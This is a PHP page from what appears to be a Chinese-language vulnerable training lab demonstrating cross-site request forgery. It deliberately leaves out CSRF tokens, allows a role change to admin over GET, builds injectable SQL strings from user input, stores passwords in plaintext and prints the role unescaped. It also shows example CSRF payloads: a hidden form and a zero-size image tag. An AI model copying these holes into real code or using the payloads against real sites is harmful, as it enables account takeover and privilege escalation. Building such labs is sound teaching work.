<?php
session_start();
require_once '../config.php';

// CSRF 漏洞模块
$msg = '';

// ====== 漏洞：无CSRF Token的密码修改 ======
if (isset($_POST['new_password']) && isset($_POST['confirm'])) {
    $new_pass = $_POST['new_password'];
    $confirm = $_POST['confirm'];
    if ($new_pass === $confirm) {
        // ⚠️ 漏洞：没有任何 CSRF token 验证
        $user_id = $_SESSION['user_id'];
        $sql = "UPDATE users SET password = '$new_pass' WHERE id = $user_id";
        if ($conn->query($sql)) {
            $msg = "✅ 密码修改成功！新密码: $new_pass";
        }
    } else {
        $msg = "❌ 两次密码不一致";
    }
}

// ====== 漏洞：GET方式修改用户信息 ======
if (isset($_GET['action']) && $_GET['action'] === 'change_role') {
    // ⚠️ 漏洞：通过GET请求即可修改用户权限
    $user_id = $_SESSION['user_id'];
    $new_role = isset($_GET['role']) ? $_GET['role'] : 'user';
    $sql = "UPDATE users SET role = '$new_role' WHERE id = $user_id";
    $conn->query($sql);
    $_SESSION['role'] = $new_role;
    $msg = "✅ 角色已更改为: $new_role（通过GET请求！）";
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🔗 CSRF跨站请求伪造 - 靶场</title>
<link rel="stylesheet" href="../assets/style.css">
</head>
<body>
<div class="container">
    <h1>🔗 CSRF跨站请求伪造</h1>
    <div class="vuln-card">
        <h2>📖 漏洞说明</h2>
        <p>密码修改和角色变更没有任何CSRF Token验证，攻击者可以构造恶意页面让已登录用户执行操作。</p>
        <p><strong>当前用户：</strong><?= htmlspecialchars($_SESSION['username']) ?> | <strong>角色：</strong><?= $_SESSION['role'] ?></p>
    </div>

    <?php if ($msg): ?><div style="color:#00ff88;background:#0a0e17;padding:10px;border-radius:6px;margin:15px 0;"><?= $msg ?></div><?php endif; ?>

    <!-- 密码修改表单（无CSRF保护） -->
    <div class="section">
        <h2>🔑 密码修改（无CSRF Token）</h2>
        <form method="POST" style="margin:15px 0;">
            <div style="margin:5px 0;">
                <label>新密码：</label>
                <input type="password" name="new_password" style="padding:8px;width:200px;">
            </div>
            <div style="margin:5px 0;">
                <label>确认密码：</label>
                <input type="password" name="confirm" style="padding:8px;width:200px;">
            </div>
            <button type="submit">修改密码</button>
        </form>
        <div class="exploit-box">
            <h3>💥 EXP：构造恶意页面</h3>
            <pre>&lt;form action="http://靶场/csrf/" method="POST"&gt;
    &lt;input type="hidden" name="new_password" value="hacked123"&gt;
    &lt;input type="hidden" name="confirm" value="hacked123"&gt;
    &lt;input type="submit" value="点击领取奖励！"&gt;
&lt;/form&gt;</pre>
            <p>用户点击后，密码被修改为 <code>hacked123</code></p>
        </div>
    </div>

    <!-- GET型CSRF -->
    <div class="section">
        <h2>🔓 GET型CSRF - 权限提升</h2>
        <p>点击下方链接即可修改角色（无需任何验证）：</p>
        <p><a href="?action=change_role&role=admin" style="color:#ffaa00;">?action=change_role&role=admin</a></p>
        <div class="exploit-box">
            <h3>💥 EXP：图片标签CSRF</h3>
            <pre>&lt;img src="http://靶场/csrf/?action=change_role&role=admin" width="0" height="0"&gt;
用户只需访问此页面，无需点击任何按钮！</pre>
        </div>
    </div>

    <p><a href="../">← 返回首页</a></p>
</div>
</body>
</html>
